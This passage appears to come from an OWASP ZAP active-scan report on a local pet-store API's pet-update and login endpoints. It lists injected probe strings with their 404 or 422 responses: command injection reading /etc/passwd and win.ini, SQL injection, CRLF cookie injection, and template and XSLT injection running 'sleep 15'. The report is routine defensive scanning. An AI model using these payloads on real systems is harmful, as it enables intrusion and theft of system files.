* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe\"")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe\"&cat /etc/passwd&\"")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe\"&type %SYSTEMROOT%\\win.ini&\"")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe\";cat /etc/passwd;\"")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe\";get-help")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe\"|type %SYSTEMROOT%\\win.ini")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe|type %SYSTEMROOT%\\win.ini")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("Set-cookie: Tamper=6035501d-197f-4437-86b9-5c82e87e701a")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("URL='http://8225419074784479462.owasp.org'")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("VeemEacRsuoUtTZAKFPnbZZOlWEhXrrbcvkrNvSaAMhEGevwQIZxmvpPuDDqkHaDkUtAadlBFornRRHrOpRxBWsKBbmoocJkCAhhmRVSnFYxyAJspqYmvBhAAHJjgdJxSqRxFLJAJBBfnegSVQEouTGFFWcUNerUyHVUkADVKCNwquPTwXqwHpfRJaunBhachByBjgePJbHoMiHnpBswaaMTJWDcrrjTAuhwjqDvrAgEFDLTEkEOhZEhKeZbqZpZYxiYmnXGPUNGRnhKQxdDumLgkoSNhtWydbliXUCAsQKNJygSrxQoxcNaZcnyCLKGesmpJSbmxUeVVVEKtUeDsRnymJFcYBkaUqfrvuKJARUaMIPWUjjohWKZHFUefRYqWoUGSFqJLaWQCJYQgMCHwjdWKajCDrHCdhoNriKYyvuivKdJyJARLEcXxdgBRnEAygkdjPVYGbOWfbNXaQSiBWtAOHGgucEvihybpYyoumOTKtpfgPgxlEhCuAplBuG)`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("ZAP %1!s%2!s%3!s%4!s%5!s%6!s%7!s%8!s%9!s%10!s%11!s%12!s%13!s%14!s%15!s%16!s%17!s%18!s%19!s%20!s%21!n%22!n%23!n%24!n%25!n%26!n%27!n%28!n%29!n%30!n%31!n%32!n%33!n%34!n%35!n%36!n%37!n%38!n%39!n%40!n\n")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("ZAP")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("ZAP%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s\n")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("\"")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("\"'")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("\"+response.write(491,267*972,707)+\"")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("\"/><xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("\";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var=\"")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("\"><!--#EXEC cmd=\"dir \\\"--><")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("\"><!--#EXEC cmd=\"ls /\"--><")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("]]>")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("any?\nSet-cookie: Tamper=6035501d-197f-4437-86b9-5c82e87e701a")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("any?\r\nSet-cookie: Tamper=6035501d-197f-4437-86b9-5c82e87e701a")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("any?\r\nSet-cookie: Tamper=6035501d-197f-4437-86b9-5c82e87e701a\r\n")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("any\nSet-cookie: Tamper=6035501d-197f-4437-86b9-5c82e87e701a")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("any\r\nSet-cookie: Tamper=6035501d-197f-4437-86b9-5c82e87e701a")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("any\r\nSet-cookie: Tamper=6035501d-197f-4437-86b9-5c82e87e701a\r\n")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("cat /etc/passwd")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("get-help")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("http://\\8225419074784479462.owasp.org")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("http://www.google.com")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("http://www.google.com/")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("http://www.google.com/search?q=ZAP")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("http://www.google.com:80/")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("http://www.google.com:80/search?q=ZAP")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("https://8225419074784479462%2eowasp%2eorg")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("https://8225419074784479462.owasp.org")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("https://8225419074784479462.owasp.org/?John Doe")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("https://\\8225419074784479462.owasp.org")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("response.write(491,267*972,707)")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("system-property('xsl:vendor')/>")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("type %SYSTEMROOT%\\win.ini")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("www.google.com")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("www.google.com/")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("www.google.com/search?q=ZAP")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("www.google.com:80/")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("www.google.com:80/search?q=ZAP")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("zj 6350*8257 zj")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("zj#set($x=7147*2276)${x}zj")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("zj#{9500*4902}zj")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("zj${3138*4371}zj")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("zj<%=5376*7919%>zj")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("zj<p th:text=\"${8568*7879}\"></p>zj")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("zj{#6849*5379}zj")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("zj{8803*8207}zj")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("zj{@5104*9355}zj")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("zj{@math key=\"5042\" method=\"multiply\" operand=\"9037\"/}zj")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("zj{{28700|add:70980}}zj")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("zj{{2879*8518}}zj")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("zj{{=2261*1602}}zj")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("zj{{print \"9662\" \"6251\"}}zj")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("{system(\"sleep 15\")}")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("{{= global.process.mainModule.require('child_process').execSync('sleep 15').toString() }}")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("{{\"\".__class__.__mro__[1].__subclasses__()[157].__repr__.__globals__.get(\"__builtins__\").get(\"__import__\")(\"subprocess\").check_output(\"sleep 15\")}}")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("{{__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}}")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("{{range.constructor(\"return eval(\\\"global.process.mainModule.require('child_process').execSync('sleep 15').toString()\\\")\")()}}")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/ ()("John Doe")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("#set($engine=\"\")\n#set($proc=$engine.getClass().forName(\"java.lang.Runtime\").getRuntime().exec(\"sleep 15\"))\n#set($null=$proc.waitFor())\n${null}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("#{%x(sleep 15)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("#{global.process.mainModule.require('child_process').execSync('sleep 15').toString()}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}\\")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("${__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("';print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var='")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("+response.write({0}*{1})+")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("5;URL='https://8225419074784479462.owasp.org'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("5;URL='https://8225419074784479462.owasp.org/?John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("8225419074784479462.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()(";")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()(";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("<!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("<!--#EXEC cmd=\"dir \\\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("<!--#EXEC cmd=\"ls /\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("<")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("<#assign ex=\"freemarker.template.utility.Execute\"?new()> ${ ex(\"sleep 15\") }")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("<%= global.process.mainModule.require('child_process').execSync('sleep 15').toString()%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("<%=%x(sleep 15)%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("<xsl:value-of select=\"document('http://host.docker.internal:22')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("<xsl:value-of select=\"php:function('exec','erroneous_command 2>&amp;1')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("<xsl:variable name=\"rtobject\" select=\"runtime:getRuntime()\"/>\n<xsl:variable name=\"process\" select=\"runtime:exec($rtobject,'erroneous_command')\"/>\n<xsl:variable name=\"waiting\" select=\"process:waitFor($process)\"/>\n<xsl:value-of select=\"$process\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe AND 1=1 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe AND 1=2 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe OR 1=1 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe&cat /etc/passwd&")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe&type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe' AND '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe' AND '1'='2' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe' OR '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
